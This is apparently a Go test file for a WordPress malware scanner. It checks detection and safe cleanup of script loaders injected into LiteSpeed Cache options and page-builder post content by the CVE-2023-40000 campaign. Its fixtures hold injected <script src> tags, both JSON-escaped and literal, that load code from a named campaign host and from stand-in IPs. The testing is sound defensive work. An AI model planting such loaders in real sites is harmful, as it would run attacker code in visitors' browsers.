package checks

import (
	"context"
	"fmt"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/mysqlclient"
)

// The campaign against CVE-2023-40000 stores its loader in a LiteSpeed Cache
// status option, JSON-encoded, which escapes every forward slash. The script
// regex requires "//" after the scheme, so "https:\/\/host\/payload.js" never
// matched and no script host was ever extracted from a real payload.
func TestExternalScriptHostsSeesJSONEscapedSlashes(t *testing.T) {
	value := `{"cdn_setup_err":"<script src=https:\/\/zeroday2024.com\/admin-bar-reloaded.min.js><\/script>"}`

	hosts := externalScriptHosts(value)

	if len(hosts) != 1 || hosts[0] != "zeroday2024.com" {
		t.Fatalf("hosts = %v, want [zeroday2024.com]", hosts)
	}
}

// Removing a literal loader must not permit a write while an escaped loader
// remains. The serialized wrapper also makes slash normalization destructive.
func TestEscapedPayloadBlocksPartialAutoClean(t *testing.T) {
	escaped := `{"cdn_setup_err":"<script src=http:\/\/198.51.100.7\/speed.js><\/script>"}`
	literal := `<script src=http://203.0.113.9/loader.js></script>`
	for name, value := range map[string]string{
		"json":                  fmt.Sprintf(`[%s,"%s"]`, escaped, literal),
		"serialized json":       fmt.Sprintf(`a:1:{s:7:"message";s:%d:"%s";}`, len(escaped+literal), escaped+literal),
		"ordinary HTTPS notice": fmt.Sprintf(`[%s,"%s"]`, strings.ReplaceAll(escaped, `http:\/\/198.51.100.7`, `https:\/\/loader.example.com`), literal),
	} {
		t.Run(name, func(t *testing.T) {
			queries := 0
			withOptionExec(t, func(string, []any) (int64, error) { queries++; return 1, nil })
			if removed := removeMaliciousScripts(value); removed == value || !strings.Contains(removed, `<\/script>`) {
				t.Fatal("fixture must remove the literal loader and leave the escaped bytes intact")
			}
			if backupAndCleanOption(wpDBCreds{dbName: "alice_wp"}, "wp_", "litespeed.cdn_setup._summary", value, "http://198.51.100.7/speed.js", nil) == nil {
				t.Fatal("partial removal claimed a clean")
			}
			if queries != 0 {
				t.Fatalf("partial removal issued %d database queries", queries)
			}
		})
	}
}

func TestDBCleanOptionRefusesPartialNoticeCleanup(t *testing.T) {
	withSiteLogin(t, nil)
	withMockOS(t, wpConfigFixture(t, "alice", wpConfigBodyFor("alice_wp")))
	value := `["<script src=http://203.0.113.9/loader.js></script>",` +
		`{"cdn_setup_err":"<script src=https:\/\/loader.example.com\/speed.js><\/script>"}]`
	writes := 0
	withOptionExec(t, func(string, []any) (int64, error) { writes++; return 1, nil })
	mysqlclient.SetPerAccountQueryForTest(func(_ context.Context, _ mysqlclient.Creds, query string, _ ...any) ([]string, error) {
		if strings.HasPrefix(query, "SELECT option_value") {
			return []string{strings.ReplaceAll(value, `\`, `\\`)}, nil
		}
		writes++
		return nil, nil
	})
	t.Cleanup(func() { mysqlclient.SetPerAccountQueryForTest(nil) })
	for _, preview := range []bool{true, false} {
		result := DBCleanOption("alice", "litespeed.cdn_setup._summary", preview)
		if result.Success || !strings.Contains(result.Message, "Failed to remove all malicious scripts") {
			t.Errorf("preview=%t accepted a partial notice cleanup: %+v", preview, result)
		}
	}
	if writes != 0 {
		t.Fatalf("partial notice cleanup issued %d writes", writes)
	}
}

// Same payload, reached through the malicious-URL classifier: an injected
// loader on a throwaway host must still yield its URL once the escaping is
// undone, so the Critical path is not blind to the encoded form.
func TestMaliciousScriptURLSeesJSONEscapedSlashes(t *testing.T) {
	value := `{"cdn_setup_err":"<script src=http:\/\/198.51.100.7\/speed.js><\/script>"}`

	got := extractMaliciousScriptURL(value)

	if !strings.Contains(got, "198.51.100.7") {
		t.Fatalf("extractMaliciousScriptURL = %q, want the raw-IP loader URL", got)
	}
}

// Page builders store their content as JSON in post rows, so a loader
// injected there arrives with escaped slashes as well.
func TestPostScriptScanSeesJSONEscapedSlashes(t *testing.T) {
	content := `{"settings":{"html":"<script src=http:\/\/203.0.113.9\/loader.js><\/script>"}}`

	if !hasMaliciousExternalScriptInPost(content) {
		t.Fatal("escaped raw-IP loader in post content not detected")
	}
}

// Detection and removal stay paired: the remover works on the literal bytes,
// and rewriting an escaped payload inside a JSON or serialised blob would
// leave the stored structure inconsistent. Auto-response must therefore
// decline to write, leaving the finding for an operator to act on, rather
// than persisting a value that still carries the loader.
func TestEscapedPayloadIsNotAutoCleaned(t *testing.T) {
	value := `{"cdn_setup_err":"<script src=http:\/\/198.51.100.7\/speed.js><\/script>"}`
	var wrote bool
	withOptionExec(t, func(string, []any) (int64, error) { wrote = true; return 1, nil })

	cleaned := backupAndCleanOption(wpDBCreds{dbName: "alice_wp"}, "wp_", "litespeed.cdn_setup._summary", value, "http://198.51.100.7/speed.js", nil) == nil

	if cleaned {
		t.Fatal("backupAndCleanOption claimed a clean for an escaped payload")
	}
	if wrote {
		t.Fatal("backupAndCleanOption wrote to the database for an escaped payload")
	}
}
